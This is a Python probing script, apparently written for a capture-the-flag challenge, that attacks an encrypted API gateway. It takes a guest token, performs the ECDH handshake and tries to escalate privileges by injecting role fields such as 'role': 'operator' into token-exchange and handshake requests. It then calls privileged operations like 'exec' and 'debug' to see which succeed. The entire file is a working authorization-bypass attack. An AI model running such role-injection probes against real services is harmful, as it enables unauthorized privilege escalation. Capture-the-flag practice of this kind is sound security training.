#!/usr/bin/env python3
"""Two probes:
 A) /api/token/exchange with session-identifying fields from a real handshake (sid etc.)
 B) handshake with role-ish extras, then check whether the session got elevated:
    status channel, and whether operator-ish ops stop returning bad envelope.
"""
import sys, json, time, base64
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

def post(path, obj):
    return gw.http_post_json(path, obj)

def mkpub():
    priv = ec.generate_private_key(ec.SECP256R1())
    return priv, base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()

def main():
    # get guest token
    st, hd, b = post("/api/session", {})
    tok = json.loads(b)["guest_token"]
    print("token ok", flush=True)
    time.sleep(1.0)

    # A) exchange with sid fields
    priv, cpub = mkpub()
    st, hd, hb = post("/api/transport/handshake", {"guest_token": tok, "client_pub": cpub})
    hs = json.loads(hb)
    sid = hs["sid"]
    print("sid", sid, flush=True)
    time.sleep(1.0)
    for body in [{"sid": sid}, {"session_id": sid}, {"session": sid}, {"id": sid},
                 {"sid": sid, "guest_token": tok}, {"sid": sid, "token": tok},
                 {"sid": sid, "role": "operator"}, {"gateway_sid": sid}]:
        st, hd, b = post("/api/token/exchange", body)
        print("EXCH", json.dumps(body)[:80], "=>", st, b[:200], flush=True)
        time.sleep(1.0)

    # B) handshake with extras then op tests
    extras = [{"role": "operator"}, {"typ": "operator"}, {"channel": "oa"}, {"access": "oa"},
              {"level": "oa"}, {"scope": "operator"}, {"operator": True}, {"as": "operator"},
              {"role": "operator", "channel": "oa", "scope": "operator", "access": "oa", "level": "oa"}]
    for ex in extras:
        priv, cpub = mkpub()
        body = {"guest_token": tok, "client_pub": cpub}; body.update(ex)
        st, hd, hb = post("/api/transport/handshake", body)
        if st != 200:
            print("HS FAIL", ex, st, hb[:120], flush=True); time.sleep(1.0); continue
        j = json.loads(hb)
        # derive key
        spb = base64.b64decode(j["server_pub"])
        sp = ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), spb)
        shared = priv.exchange(ec.ECDH(), sp)
        from cryptography.hazmat.primitives import hashes
        from cryptography.hazmat.primitives.kdf.hkdf import HKDF
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
        key = HKDF(algorithm=hashes.SHA256(), length=32, salt=base64.b64decode(j["salt"]), info=gw.INFO).derive(shared)
        g = gw.Gateway(); g.key = AESGCM(key); g.sid = j["sid"]; g.seq = 0
        r = g.call("status", {})
        ch = r.get("channel") if isinstance(r, dict) else None
        # probe a few ops
        diffs = []
        for op in ["archive", "read", "debug", "operator", "exec"]:
            rr = g.call(op, {})
            ss = json.dumps(rr)
            if '"bad envelope"' not in ss:
                diffs.append((op, ss[:120]))
            time.sleep(0.6)
        print("HS+", json.dumps(ex)[:80], "status.channel=", ch, "diffs=", diffs, flush=True)
        time.sleep(1.0)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
